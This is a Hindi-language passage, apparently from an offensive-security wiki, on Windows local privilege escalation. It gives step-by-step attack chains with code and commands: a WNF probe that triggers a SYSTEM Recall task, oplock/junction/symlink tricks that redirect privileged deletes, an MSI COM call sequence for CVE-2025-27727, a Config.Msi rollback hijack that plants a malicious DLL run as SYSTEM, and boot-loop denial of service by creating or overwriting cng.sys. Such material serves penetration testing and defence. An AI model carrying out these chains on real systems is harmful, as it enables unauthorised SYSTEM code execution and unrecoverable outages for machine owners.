अपलोड हैंडलर में सटीक पथ-निर्माण और समय-क्रम, सबडायरेक्टरी पर उपयोगकर्ता के प्रभावी हटाने/बनाने के अधिकार, गंतव्य की प्रभावी ACL, लेखक द्वारा रीपार्स पॉइंट का अनुसरण किए जाने की स्थिति, और उस गंतव्य में वेब सर्वर द्वारा फ़ाइलें चलाई जाती हैं या नहीं—इन सबकी जाँच करें। लेखक और वेब सर्वर की प्रक्रिया पहचानों की अलग-अलग पुष्टि करें। निष्क्रिय इन्वेंटरी से डायरेक्टरी ACL और रीपार्स मेटाडेटा दिख सकते हैं, लेकिन इससे हैंडलर का व्यवहार या भविष्य में जंक्शन बदलने की घटना प्रमाणित नहीं होती। यदि निष्पादन किसी सेवा खाते के रूप में होता है, तो किसी अलग टोकन-विशेषाधिकार मार्ग पर विचार करने से पहले **वास्तविक प्रक्रिया टोकन** की जाँच करें।

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>WNF द्वारा ट्रिगर की गई विशेषाधिकार-युक्त निर्धारित कार्य की सफ़ाई

ऐसा निर्धारित कार्य जो मैन्युअल निष्पादन को अस्वीकार करता है, फिर भी कोई गैर-विशेषाधिकार प्राप्त ट्रिगर उजागर कर सकता है। विशेषाधिकार प्राप्त कार्य का ऑडिट करते समय, उसका XML निर्यात करें और उसके कार्य DACL, प्रिंसिपल तथा ऐक्शन के साथ-साथ **सभी** ट्रिगर्स की जाँच करें। विशेष रूप से, `WnfStateChangeTrigger` एक Windows Notification Facility (WNF) स्थिति का नाम बताता है; यदि उस सुरक्षित की जा सकने वाली स्थिति में वर्तमान उपयोगकर्ता को अपडेट प्रकाशित करने की अनुमति है, तो उपयोगकर्ता कॉन्फ़िगर की गई पहचान के तहत कार्य को अप्रत्यक्ष रूप से शुरू कर सकता है, भले ही `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

उदाहरण के लिए, Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` कार्य SYSTEM के रूप में चलता था, मानक उपयोगकर्ता से WNF स्थिति `7508BCA32C079E41` के अपडेट स्वीकार करता था, और फिर Recall अक्षम होने पर भी `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` की जाँच करता था।<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

पहुंच की संभावना जाँचने के लिए, `ZwUpdateWnfStateData` को `ntdll.dll` से हल करें, आठ-बाइट स्थिति नाम के लिए खाली अपडेट भेजें, और लौटाए गए स्टेटस का कार्य के अंतिम-रन डेटा या Procmon गतिविधि से मिलान करें। निम्नलिखित सरलीकृत प्रोब Recall कार्य के उदाहरण में मौजूद बाइट अनुक्रम का उपयोग करता है; परीक्षणाधीन कार्य के लिए निर्यात किए गए बाइट इसके स्थान पर रखें।<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>पुनरावर्ती सफ़ाई को विशेषाधिकार-युक्त विलोपन में बदलना

उपयोगी प्रिमिटिव केवल ट्रिगर नहीं, बल्कि हमलावर-नियंत्रित डायरेक्टरी स्वीकार करने वाला विशेषाधिकार-युक्त सफ़ाई रूटीन है। गणना से लेकर अंतिम परिवर्तन तक की कार्रवाई का पता लगाएँ: प्रोफ़ाइल/सत्र की खोज, वाइल्डकार्ड से चुने गए चाइल्ड, `SHCreateItemFromParsingName`, और `IFileOperation::DeleteItem` इस बात के पुख्ता संकेत हैं कि पहले जाँचे गए पाथनेम को बाद में पुनरावर्ती रूप से ट्रैवर्स किया जाएगा। यदि वंशजों को विश्वसनीय डायरेक्टरी हैंडल के सापेक्ष नहीं खोला जाता और विलोपन से पहले उनकी पुष्टि नहीं की जाती, तो हमलावर गणना और उपयोग के बीच रिज़ॉल्यूशन बदल सकता है।<sup>[[43]](#references)</sup>

WNF ट्रिगर को नीचे बताए गए [oplock, junction और Object Manager symlink substitution](#from-folder-contents-delete-to-system-eop) के साथ जोड़ें: oplock, वैध चाइल्ड चुन लेने के बाद क्लीनर को रोक देता है, जबकि लिखने योग्य पूर्वज को बदल दिया जाता है, ताकि फिर से शुरू हुआ विशेषाधिकार-युक्त विलोपन `\RPC Control` के रास्ते संरक्षित लक्ष्य तक पहुँचे। Recall शृंखला में इसके परिणामस्वरूप SYSTEM द्वारा `C:\Config.Msi` का विलोपन हुआ, जो दस्तावेज़ीकृत MSI rollback तकनीक के लिए आवश्यक था।<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>नेस्टेड वंशज सतही reparse-point सुधारों को निष्प्रभावी करते हैं

केवल हमलावर-नियंत्रित मूल डायरेक्टरी और उसके तुरंत नीचे के चाइल्ड की पुष्टि करने से पाथनेम-आधारित पुनरावर्ती विलोपन सुरक्षित नहीं होता। जाँची गई उन ऑब्जेक्ट्स को वैध ही रखें और junction/oplock substitution को उनके नीचे के किसी अतिरिक्त चाइल्ड में ले जाएँ; `IFileOperation::DeleteItem` अंततः उस अप्रमाणित वंशज तक पहुँचता है और उसके नए लक्ष्य का अनुसरण करता है। CVE-2026-20941 ठीक इसी तरह के अधूरे सुधार के कारण बना: Recall के पहले पैच ने `UKP` और GUID-जैसी डायरेक्टरी की पुष्टि की, लेकिन पुरानी पुनरावर्ती विलोपन कार्रवाई बरकरार रखी।<sup>[[43]](#references)</sup>

सुरक्षित तरीका यह है कि **हर वंशज** को पहले से विश्वसनीय डायरेक्टरी हैंडल के सापेक्ष खोलें, अंतिम रिज़ॉल्व किए गए पाथ/ऑब्जेक्ट को प्राप्त करके सत्यापित करें, और विलोपन की स्थिति उसी सत्यापित हैंडल पर लागू करें। किसी प्रीफ़िक्स की पुष्टि करके फिर पाथ-आधारित पुनरावर्ती विलोपन पर वापस न जाएँ। पैच की समीक्षा के दौरान, वास्तविक कॉल साइट पर मौजूद संरचनाओं की भी जाँच करें: इस मामले में, `OBJECT_ATTRIBUTES` पर `NtCreateFile` की रनटाइम जाँच से गैर-शून्य `RootDirectory` और सापेक्ष `{GUID}\\secure_file.lock` नाम दिखा, जिससे भ्रामक डीकंपाइलर आउटपुट गलत साबित हुआ, जिसमें दूसरे `FILE_DELETE_ON_CLOSE` प्रिमिटिव का संकेत दिया गया था।<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>मनमानी फ़ोल्डर हटाने/स्थानांतरित करने/नाम बदलने से SYSTEM EoP तक

इस तकनीक का वर्णन [**इस ब्लॉग पोस्ट में**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) किया गया है, साथ ही एक्सप्लॉइट कोड [**यहाँ उपलब्ध है**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)।<sup>[[31]](#references)[[32]](#references)</sup>

यह हमला मूल रूप से अनइंस्टॉल प्रक्रिया के दौरान वैध फ़ाइलों को दुर्भावनापूर्ण फ़ाइलों से बदलने के लिए Windows Installer की रोलबैक सुविधा का दुरुपयोग करने पर आधारित है। इसके लिए हमलावर को एक **दुर्भावनापूर्ण MSI इंस्टॉलर** बनाना होगा, जिसका उपयोग `C:\Config.Msi` फ़ोल्डर को हाइजैक करने के लिए किया जाएगा, जिसका उपयोग बाद में Windows Installer अन्य MSI पैकेजों को अनइंस्टॉल करते समय रोलबैक फ़ाइलें संग्रहीत करने के लिए करेगा; इन रोलबैक फ़ाइलों में दुर्भावनापूर्ण पेलोड शामिल करने के लिए बदलाव किया गया होगा।

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Windows Installer COM क्लीनअप-पाथ इंजेक्शन (CVE-2025-27727)

कम विशेषाधिकार वाला क्लाइंट `CMsiConfigurationManager` COM ऑब्जेक्ट (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`) के ज़रिए SYSTEM `msiexec.exe` सेवा तक पहुँच सकता है। रिवर्स इंजीनियरिंग से संबंधित `IMsiServer` कॉल की पहचान `MsiBeginTransactionW` के रूप में vtable ऑफ़सेट `0xA0` पर, `SetEEUIDirectoryAndFilter` के रूप में `0xC8` पर, और `CleanupTempPackages` के रूप में `0x50` पर हुई। ये नाम और ऑफ़सेट रिवर्स-इंजीनियरिंग से प्राप्त किए गए हैं और अलग-अलग बिल्ड में भिन्न हो सकते हैं।<sup>[[41]](#references)</sup>

गैर-प्रशासक के मामले में, `SetEEUIDirectoryAndFilter` दिए गए पथ को `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS`, और `FILE_FLAG_OPEN_REPARSE_POINT` के साथ खोलते समय ही कॉलर का प्रतिरूपण करता है। इससे साबित होता है कि कॉलर फ़ोल्डर को मिटा सकता है और रि-पार्स पॉइंट का अनुसरण करने से बचता है, लेकिन यह **न तो** जाँचे गए फ़ाइल ऑब्जेक्ट को बाद के क्लीनअप से जोड़ता है, न ही यह साबित करता है कि उसे Windows Installer ने बनाया था।<sup>[[41]](#references)</sup>

`MsiBeginTransactionW` के बाद, `SetEEUIDirectoryAndFilter` कॉलर के फ़िल्टर आर्ग्युमेंट की परवाह किए बिना पथ को फ़ोल्डर के रूप में शेड्यूल करता है। सेवा `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages` के अंतर्गत एक नामित `REG_DWORD` मान लिखती है: मान का नाम कॉलर-नियंत्रित पथ होता है और डेटा `0x00000002` फ़ोल्डर फ़्लैग होता है। इसके बाद `CleanupTempPackages(NULL, FALSE)` सीधे क्लीनअप में प्रवेश करता है। इसका उच्च विशेषाधिकार वाला वर्कर रजिस्ट्री मानों की गणना करता है और पथ के स्रोत की जाँच किए बिना फ़ोल्डर प्रविष्टियों को रिकर्सिव `FDeleteFolder` को सौंपता है। यदि सामान्य रूप से हटाना विफल हो जाए, तो कोड `LockdownPath` भी कॉल करता है, फ़ाइल विशेषताएँ साफ़ करता है और फिर से प्रयास करता है।<sup>[[41]](#references)</sup>

`msi.dll` से प्राप्त न्यूनतम कॉल क्रम यह है:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

उपयोगी प्रिमिटिव जंक्शन रीडायरेक्ट नहीं, बल्कि पथ का पुनः उपयोग है। हमलावर द्वारा बनाया गया `C:\Config.Msi` रजिस्टर करें, उसे हटाएँ और Windows Installer को बाद में उसी पाथनेम पर संरक्षित रोलबैक डेटा के साथ उसे फिर से बनाने दें। क्लीनअप पुराने `TempPackages` नाम पर भरोसा करता है और नई डायरेक्टरी को SYSTEM के रूप में हटा देता है। इससे `FILE_FLAG_OPEN_REPARSE_POINT` से निर्धारित सुरक्षा सीमा और रीडायरेक्शन-ट्रस्ट शमन निष्प्रभावी हो जाते हैं, क्योंकि किसी रि-पार्स पॉइंट की आवश्यकता नहीं होती।<sup>[[41]](#references)</sup>

हटाने का यह प्रिमिटिव नीचे दी गई रोलबैक शृंखला के अनुकूल है: अलग `Installer\Folders` रिकॉर्ड को सुरक्षित रखें, संरक्षित `C:\Config.Msi` को हटाएँ, उसे NULL DACL के साथ फिर बनाएँ और इंस्टॉलर द्वारा DACL को सख़्त किए जाने से पहले `WRITE_DAC` की अनुमति वाला हैंडल बनाए रखें। पहले से खोला गया हैंडल `NtSetSecurityObject` के साथ उदार DACL बहाल कर सकता है; इसके बाद रोलबैक फिर शुरू होने से पहले जनरेट हुई `.rbs` को बदला जा सकता है।<sup>[[41]](#references)</sup>

Microsoft ने नए फ़ीचर गेट के सक्षम होने पर `CMsiTransaction::SetEEUIDirectoryAndFilter` को `ScheduleFileOrFolderDelete` कॉल करने से रोककर इस पथ को ठीक किया। COM कॉल अब भी सफलता लौटा सकती है, लेकिन अब हमलावर-नियंत्रित पथ को `TempPackages` में नहीं डालती। किसी मेथड का सफलतापूर्वक लौटना पैच की जाँच मानने के बजाय अप्रैल 2025 के Windows सुरक्षा अपडेट लागू करें।<sup>[[41]](#references)[[42]](#references)</sup>

संक्षेप में, तकनीक इस प्रकार है:

1. **चरण 1 – हाइजैक की तैयारी ( `C:\Config.Msi` को खाली रखें)**

- चरण 1: MSI इंस्टॉल करें
    - एक `.msi` बनाएँ जो किसी लिखने योग्य फ़ोल्डर (`TARGETDIR`) में एक हानिरहित फ़ाइल (जैसे, `dummy.txt`) इंस्टॉल करे।
    - इंस्टॉलर को **"UAC अनुपालनकर्ता"** के रूप में चिह्नित करें, ताकि **गैर-व्यवस्थापक उपयोगकर्ता** इसे चला सके।
    - इंस्टॉल के बाद फ़ाइल का एक **हैंडल** खुला रखें।

- चरण 2: अनइंस्टॉल शुरू करें
    - उसी `.msi` को अनइंस्टॉल करें।
    - अनइंस्टॉल प्रक्रिया फ़ाइलों को `C:\Config.Msi` में ले जाना और उनका नाम बदलकर `.rbf` फ़ाइलें (रोलबैक बैकअप) करना शुरू करती है।
    - `GetFinalPathNameByHandle` का उपयोग करके **खुले फ़ाइल हैंडल की जाँच करते रहें** , ताकि पता चल सके कि फ़ाइल कब `C:\Config.Msi\<random>.rbf` बनती है।

- चरण 3: कस्टम सिंकिंग
    - `.msi` में एक **कस्टम अनइंस्टॉल कार्रवाई (`SyncOnRbfWritten`)** शामिल है, जो:
        - `.rbf` लिखे जाने पर संकेत देती है।
        - फिर अनइंस्टॉल जारी रखने से पहले किसी अन्य इवेंट का **इंतज़ार करती है**।

- चरण 4: `.rbf` को हटने से रोकें
    - संकेत मिलने पर, `FILE_SHARE_DELETE` के बिना **`.rbf` फ़ाइल खोलें**—इससे **उसे हटाया नहीं जा सकेगा**।
    - फिर **वापस संकेत भेजें** , ताकि अनइंस्टॉल पूरा हो सके।
    - Windows Installer `.rbf` को हटाने में विफल रहता है, और चूँकि वह सारी सामग्री नहीं हटा पाता, इसलिए **`C:\Config.Msi` हटाया नहीं जाता**।

- चरण 5: `.rbf` को मैन्युअल रूप से हटाएँ
    - आप (हमलावर) `.rbf` फ़ाइल को मैन्युअल रूप से हटाते हैं।
    - अब **`C:\Config.Msi` खाली है**, और हाइजैक किए जाने के लिए तैयार है।

> इस बिंदु पर, **SYSTEM-स्तर की मनमाने फ़ोल्डर को हटाने वाली भेद्यता सक्रिय करें** , ताकि `C:\Config.Msi` हटाया जा सके।

2. **चरण 2 – रोलबैक स्क्रिप्ट को दुर्भावनापूर्ण स्क्रिप्ट से बदलना**

- चरण 6: कमज़ोर ACL के साथ `C:\Config.Msi` फिर से बनाएँ
    - `C:\Config.Msi` फ़ोल्डर को स्वयं फिर से बनाएँ।
    - **कमज़ोर DACL** सेट करें (जैसे, Everyone:F), और `WRITE_DAC` के साथ **एक हैंडल खुला रखें**।

- चरण 7: एक और इंस्टॉल चलाएँ
    - `.msi` को फिर से इंस्टॉल करें, इन विकल्पों के साथ:
        - `TARGETDIR`: लिखने योग्य स्थान।
        - `ERROROUT`: ऐसा वेरिएबल जो ज़बरन विफलता उत्पन्न करता है।
    - इस इंस्टॉल का उपयोग फिर से **रोलबैक** ट्रिगर करने के लिए किया जाएगा, जो `.rbs` और `.rbf` पढ़ता है।

- चरण 8: `.rbs` की निगरानी करें
    - `C:\Config.Msi` की निगरानी करने के लिए `ReadDirectoryChangesW` का उपयोग करें, जब तक कि कोई नई `.rbs` फ़ाइल दिखाई न दे।
    - उसका फ़ाइल नाम कैप्चर करें।

- चरण 9: रोलबैक से पहले सिंक करें
    - `.msi` में एक **कस्टम इंस्टॉल कार्रवाई (`SyncBeforeRollback`)** शामिल है, जो:
        - `.rbs` बनने पर एक इवेंट सिग्नल करती है।
        - फिर आगे बढ़ने से पहले **इंतज़ार करती है**।

- चरण 10: कमज़ोर ACL फिर से लागू करें
    - `.rbs created` का इवेंट मिलने के बाद:
        - Windows Installer `C:\Config.Msi` पर **मज़बूत ACL फिर से लागू करता है**।
        - लेकिन चूँकि आपके पास अभी भी `WRITE_DAC` वाला हैंडल है, इसलिए आप **कमज़ोर ACL फिर से लागू कर सकते हैं**।

> ACL **केवल हैंडल खुलने पर लागू होते हैं**, इसलिए आप अब भी फ़ोल्डर में लिख सकते हैं।

- चरण 11: नकली `.rbs` और `.rbf` रखें
    - `.rbs` फ़ाइल को एक **नकली रोलबैक स्क्रिप्ट** से ओवरराइट करें, जो Windows को यह निर्देश देती है:
        - अपनी `.rbf` फ़ाइल (दुर्भावनापूर्ण DLL) को एक **विशेषाधिकार-प्राप्त स्थान** में पुनर्स्थापित करें (जैसे, `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`)।
    - अपनी नकली `.rbf` फ़ाइल रखें, जिसमें **SYSTEM स्तर का दुर्भावनापूर्ण पेलोड DLL** हो।

- चरण 12: रोलबैक ट्रिगर करें
    - सिंक इवेंट सिग्नल करें, ताकि इंस्टॉलर फिर से काम शुरू करे।
    - एक **टाइप 19 कस्टम ऐक्शन (`ErrorOut`)** को किसी ज्ञात बिंदु पर **जानबूझकर इंस्टॉल विफल करने** के लिए कॉन्फ़िगर किया जाता है।
    - इससे **रोलबैक शुरू होता है**।

- चरण 13: SYSTEM आपका DLL इंस्टॉल करता है
    - Windows Installer:
        - आपकी दुर्भावनापूर्ण `.rbs` फ़ाइल पढ़ता है।
        - आपके `.rbf` DLL को लक्षित स्थान पर कॉपी करता है।
    - अब आपका **दुर्भावनापूर्ण DLL, SYSTEM द्वारा लोड किए जाने वाले पथ में** मौजूद है।

- अंतिम चरण: SYSTEM कोड निष्पादित करें
    - एक विश्वसनीय **ऑटो-एलिवेटेड बाइनरी** (जैसे, `osk.exe`) चलाएँ, जो आपके हाईजैक किए गए DLL को लोड करती है।
    - **धमाका**: आपका कोड **SYSTEM के रूप में** निष्पादित होता है।


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>मनमानी फ़ाइल हटाने/स्थानांतरित करने/नाम बदलने से SYSTEM EoP तक

मुख्य MSI रोलबैक तकनीक (पिछली वाली) मानती है कि आप **पूरा फ़ोल्डर** (जैसे, `C:\Config.Msi`) हटा सकते हैं। लेकिन क्या होगा अगर आपकी भेद्यता केवल **मनमानी फ़ाइलों को हटाने** की अनुमति देती है?

आप **NTFS के आंतरिक तंत्र** का फायदा उठा सकते हैं: हर फ़ोल्डर में एक छुपी हुई वैकल्पिक डेटा स्ट्रीम होती है, जिसे कहते हैं:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

यह स्ट्रीम फ़ोल्डर का **इंडेक्स मेटाडेटा** संग्रहीत करती है।

इसलिए, यदि आप किसी फ़ोल्डर की **`::$INDEX_ALLOCATION` स्ट्रीम हटाते हैं** , तो NTFS फ़ाइल सिस्टम से **पूरा फ़ोल्डर हटा देता है**।

आप यह मानक फ़ाइल हटाने वाले API का उपयोग करके कर सकते हैं, जैसे:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> भले ही आप *फ़ाइल* हटाने वाला API कॉल कर रहे हों, यह **फ़ोल्डर को ही हटा देता है**।

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>फ़ोल्डर की सामग्री हटाने से SYSTEM EoP तक
अगर आपका प्रिमिटिव आपको मनमानी फ़ाइलें/फ़ोल्डर मिटाने की अनुमति नहीं देता, लेकिन **हमलावर के नियंत्रण वाले फ़ोल्डर की सामग्री मिटाने की अनुमति देता है**, तो क्या होगा?

1. चरण 1: एक चारा फ़ोल्डर और फ़ाइल सेट अप करें
- बनाएँ: `C:\temp\folder1`
- इसके अंदर: `C:\temp\folder1\file1.txt`

2. चरण 2: `file1.txt` पर **oplock** लगाएँ
- जब कोई विशेषाधिकार प्राप्त प्रक्रिया `file1.txt` हटाने की कोशिश करती है, तो oplock **निष्पादन को रोक देता है**।

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. चरण 3: SYSTEM प्रक्रिया को ट्रिगर करें (जैसे, `SilentCleanup`)
- यह प्रक्रिया फ़ोल्डरों (जैसे, `%TEMP%`) को स्कैन करती है और उनकी सामग्री मिटाने की कोशिश करती है।
- जब यह `file1.txt` तक पहुँचती है, तो **oplock सक्रिय हो जाता है** और नियंत्रण आपके कॉलबैक को सौंप देता है।

4. चरण 4: Oplock कॉलबैक के भीतर — हटाने की कार्रवाई को दूसरी ओर मोड़ें

- विकल्प A: `file1.txt` को कहीं और ले जाएँ
    - इससे `folder1` खाली हो जाता है, बिना oplock को तोड़े।
    - `file1.txt` को सीधे न मिटाएँ — इससे oplock समय से पहले रिलीज़ हो जाएगा।

- विकल्प B: `folder1` को **जंक्शन** में बदलें:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- विकल्प C: `\RPC Control` में एक **सिमलिंक** बनाएँ:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> यह NTFS की उस आंतरिक स्ट्रीम को लक्षित करता है जो फ़ोल्डर का मेटाडेटा संग्रहीत करती है — इसे मिटाने से फ़ोल्डर मिट जाता है।

5. चरण 5: Oplock रिलीज़ करें
- SYSTEM प्रक्रिया जारी रहती है और `file1.txt` को मिटाने की कोशिश करती है।
- लेकिन अब, जंक्शन + सिमलिंक के कारण, यह वास्तव में इसे मिटा रही है:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**परिणाम**: SYSTEM द्वारा `C:\Config.Msi` मिटा दिया जाता है।

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>मनमाना फ़ोल्डर बनाने से लेकर स्थायी DoS तक

ऐसी प्रिमिटिव का फ़ायदा उठाएँ जो आपको **SYSTEM/admin के रूप में कोई भी फ़ोल्डर बनाने** देती है — भले ही **आप फ़ाइलें लिख न सकें** या **कमज़ोर अनुमतियाँ सेट न कर सकें**।

किसी **महत्वपूर्ण Windows ड्राइवर** के नाम से एक **फ़ोल्डर** बनाएँ (फ़ाइल नहीं), जैसे:
```
C:\Windows\System32\cng.sys
```

- यह पथ सामान्यतः `cng.sys` कर्नेल-मोड ड्राइवर से संबंधित होता है।
- यदि आप इसे पहले से **फ़ोल्डर के रूप में बना देते हैं**, तो Windows बूट के समय वास्तविक ड्राइवर लोड नहीं कर पाता।
- इसके बाद, Windows बूट के दौरान `cng.sys` लोड करने की कोशिश करता है।
- उसे फ़ोल्डर दिखता है, **वास्तविक ड्राइवर का पता लगाने में विफल रहता है**, और **क्रैश हो जाता है या बूट रुक जाता है**।
- कोई **वैकल्पिक उपाय** नहीं है, और बाहरी हस्तक्षेप (जैसे, बूट की मरम्मत या डिस्क तक पहुँच) के बिना **पुनर्प्राप्ति संभव नहीं** है।

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>विशेषाधिकार-युक्त लॉग/बैकअप पथ + OM सिमलिंक से मनमानी फ़ाइल ओवरराइट/बूट DoS तक

जब कोई **विशेषाधिकार-युक्त सेवा** किसी **लिखने योग्य कॉन्फ़िगरेशन** से पढ़े गए पथ पर लॉग/एक्सपोर्ट लिखती है, उस पथ को **Object Manager सिमलिंक + NTFS माउंट पॉइंट** के ज़रिए दूसरी ओर मोड़ें, ताकि विशेषाधिकार-युक्त लेखन मनमाने ओवरराइट में बदल जाए (SeCreateSymbolicLinkPrivilege **के बिना** भी)।<sup>[[15]](#references)</sup>

**आवश्यकताएँ**
- लक्ष्य पथ को संग्रहीत करने वाली कॉन्फ़िगरेशन फ़ाइल हमलावर द्वारा लिखने योग्य हो (उदा., `%ProgramData%\...\.ini`)।
- `\RPC Control` पर माउंट पॉइंट और OM फ़ाइल सिमलिंक बनाने की क्षमता (James Forshaw के [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools))।<sup>[[16]](#references)[[17]](#references)</sup>
- एक विशेषाधिकार प्राप्त ऑपरेशन जो उस पथ पर लिखता हो (लॉग, एक्सपोर्ट, रिपोर्ट)।

**उदाहरण शृंखला**
1. विशेषाधिकार प्राप्त लॉग का गंतव्य जानने के लिए कॉन्फ़िगरेशन पढ़ें, जैसे `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` `C:\ProgramData\ICONICS\IcoSetup64.ini` में।
2. बिना एडमिन अधिकारों के पथ को रीडायरेक्ट करें:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. विशेषाधिकार प्राप्त घटक द्वारा लॉग लिखने की प्रतीक्षा करें (उदा., एडमिन "टेस्ट SMS भेजें" ट्रिगर करता है)। अब लेखन `C:\Windows\System32\cng.sys` में होगा।
4. ओवरराइट किए गए लक्ष्य का निरीक्षण करें (हेक्स/PE पार्सर) और भ्रष्टाचार की पुष्टि करें; रीबूट करने पर Windows छेड़े गए ड्राइवर पथ को लोड करता है → **बूट लूप DoS**। यह किसी भी ऐसी संरक्षित फ़ाइल पर भी लागू होता है जिसे कोई विशेषाधिकार प्राप्त सेवा लिखने के लिए खोलेगी।

> आमतौर पर `cng.sys` को `C:\Windows\System32\drivers\cng.sys` से लोड किया जाता है, लेकिन यदि `C:\Windows\System32\cng.sys` में उसकी एक प्रति मौजूद हो, तो पहले उसे आज़माया जा सकता है, जिससे वह दूषित डेटा के लिए एक भरोसेमंद DoS लक्ष्य बन जाती है।



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**High Integrity से System तक**

### <span class="translation-source-anchor" id="new-service"></span>**नई सेवा**

यदि आप पहले से ही High Integrity प्रक्रिया में चल रहे हैं, तो **SYSTEM तक पहुँचने का रास्ता** आसान हो सकता है—बस **नई सेवा बनाएँ और चलाएँ**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> सेवा बाइनरी बनाते समय सुनिश्चित करें कि वह एक मान्य सेवा हो या बाइनरी आवश्यक कार्रवाइयाँ तेज़ी से करे, क्योंकि यदि वह मान्य सेवा नहीं है तो 20 सेकंड में उसे समाप्त कर दिया जाएगा।

### AlwaysInstallElevated

High Integrity प्रक्रिया से आप **AlwaysInstallElevated रजिस्ट्री प्रविष्टियाँ सक्षम** करने और _**.msi**_ रैपर का उपयोग करके रिवर्स शेल **इंस्टॉल** करने की कोशिश कर सकते हैं।\
[इसमें शामिल रजिस्ट्री कुंजियों और _.msi_ पैकेज इंस्टॉल करने के तरीके के बारे में अधिक जानकारी यहाँ उपलब्ध है।](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>High + SeImpersonate विशेषाधिकार से System तक

**आप** [**यहाँ कोड ढूँढ़ सकते हैं**](seimpersonate-from-high-to-system.md)।

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>SeDebug + SeImpersonate से पूर्ण टोकन विशेषाधिकारों तक

यदि आपके पास ये टोकन विशेषाधिकार हैं (संभवतः आपको ये पहले से ही High Integrity प्रक्रिया में मिलेंगे), तो SeDebug विशेषाधिकार के साथ आप **लगभग किसी भी प्रक्रिया को खोल** पाएँगे (संरक्षित प्रक्रियाओं को छोड़कर), प्रक्रिया का **टोकन कॉपी** कर पाएँगे और उस टोकन के साथ **कोई भी प्रक्रिया बना** पाएँगे।\
इस तकनीक का उपयोग करते समय आम तौर पर **सभी टोकन विशेषाधिकारों के साथ SYSTEM के रूप में चल रही कोई प्रक्रिया चुनी जाती है** (_हाँ, आपको SYSTEM प्रक्रियाएँ ऐसी भी मिल सकती हैं जिनके पास सभी टोकन विशेषाधिकार नहीं होते_)।\
**आप** [**प्रस्तावित तकनीक को निष्पादित करने वाले कोड का एक उदाहरण यहाँ देख सकते हैं**](sedebug-+-seimpersonate-copy-token.md)।

### <span class="translation-source-anchor" id="named-pipes"></span>**नामित पाइप**

इस तकनीक का उपयोग meterpreter, `getsystem` में विशेषाधिकार बढ़ाने के लिए करता है। इस तकनीक में **एक पाइप बनाना और फिर उस पाइप में लिखने के लिए किसी सेवा को बनाना/उसका दुरुपयोग करना** शामिल है। इसके बाद, **सर्वर** , जिसने **`SeImpersonate`** विशेषाधिकार का उपयोग करके पाइप बनाया था, पाइप के क्लाइंट (सेवा) के **टोकन का प्रतिरूपण** कर सकेगा और SYSTEM विशेषाधिकार प्राप्त करेगा।\
यदि आप [**नामित पाइप के बारे में और जानना चाहते हैं, तो इसे पढ़ें**](#named-pipe-client-impersonation)।\
